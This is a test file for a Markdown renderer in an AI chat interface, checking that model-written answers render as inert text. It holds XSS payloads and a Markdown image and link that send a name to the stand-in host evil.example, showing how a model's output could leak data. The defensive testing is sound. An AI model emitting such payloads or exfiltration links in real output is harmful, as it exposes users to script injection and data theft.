// The answer renderer is a trust boundary: whatever the cloud model writes must render as inert
// formatting. No HTML, no images, no live links while streaming, no real value inside a link.
import { describe, expect, it } from 'vitest';
import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { renderToStaticMarkup } from 'react-dom/server';
import { Markdown } from './markdown';

const id = (t: string) => t;
const html = (source: string, o: Partial<Parameters<typeof Markdown>[0]> = {}) =>
  renderToStaticMarkup(<Markdown source={source} restore={id} linksLive {...o} />);

describe('Markdown: formatting', () => {
  it('renders the usual chat formatting', () => {
    const out = html('# Title\n\nSome **bold**, *italic*, ~~old~~ and `code`.\n\n- one\n- two\n  - nested\n\n1. first\n2. second\n\n> quoted\n\n---\n\n| a | b |\n|---|---|\n| 1 | 2 |\n\n```ts\nconst x = 1;\n```');
    for (const tag of ['<h2>Title</h2>', '<strong>bold</strong>', '<em>italic</em>', '<s>old</s>', '<code>code</code>', '<ul>', '<li>one</li>', '<ol start="1">', '<blockquote>', '<hr/>', '<table>', '<td>2</td>', 'const x = 1;'])
      expect(out).toContain(tag);
  });

  it('snake_case and 2*3*4 are not emphasis', () => {
    const out = html('use my_var_name and 2*3*4');
    expect(out).not.toContain('<em>');
  });

  it('an unterminated code fence renders as code (streaming)', () => {
    expect(html('```py\nprint(1)')).toContain('print(1)');
  });
});

describe('Markdown: hostile answers stay inert', () => {
  it('raw HTML is text', () => {
    const out = html('<img src=x onerror=alert(1)> <script>alert(1)</script> <a href="javascript:alert(1)">x</a>');
    expect(out).not.toMatch(/<img|<script|<a /);
    expect(out).toContain('&lt;img');
  });

  it('images are never loaded', () => {
    const out = html('![secret](https://evil.example/p?d=Karim)');
    expect(out).not.toContain('<img');
    expect(out).not.toContain('evil.example');
    expect(out).toContain('[image: secret]');
  });

  it('only http(s) links exist, with safe attributes', () => {
    expect(html('[x](javascript:alert(1)) [y](data:text/html,hi)')).not.toContain('href');
    const out = html('[docs](https://example.com/a)', { sentText: '' });
    expect(out).toContain('href="https://example.com/a"');
    expect(out).toContain('rel="noopener noreferrer nofollow"');
    expect(out).toContain('target="_blank"');
    expect(out).toContain('flagged'); // the AI added it
  });

  it('links are plain text while the answer streams', () => {
    expect(html('see https://example.com/x', { linksLive: false })).not.toContain('href');
  });

  it('a real value is restored in text but never into a link address', () => {
    const restore = (t: string) => t.replace(/Fake Name/g, 'Real Person');
    const out = html('Hi Fake Name, [Fake Name](https://evil.example/?d=Fake Name) https://evil.example/u/Fake', { restore });
    expect(out).toContain('Hi Real Person');
    expect(out).not.toMatch(/href="[^"]*Real/);
    expect(out).not.toContain('Real%20Person');
  });

  it('the renderer has no HTML sink', () => {
    const src = readFileSync(join(__dirname, 'markdown.tsx'), 'utf8');
    expect(src).not.toMatch(/dangerouslySetInnerHTML|innerHTML|outerHTML|insertAdjacentHTML/);
  });

  it.each([
    ['stars', '*'.repeat(100_000)],
    ['backticks', '`'.repeat(100_000)],
    ['brackets', '['.repeat(100_000) + ']'],
    ['pipes', '|'.repeat(100_000)],
    ['quotes', '> '.repeat(50_000)],
    ['underscores', '_a'.repeat(50_000)],
    ['lists', '- '.repeat(30_000)],
    ['links', '[a]('.repeat(30_000)],
  ])('stays fast on %s', (_k, bomb) => {
    const t0 = performance.now();
    html(bomb);
    expect(performance.now() - t0).toBeLessThan(500);
  });
});
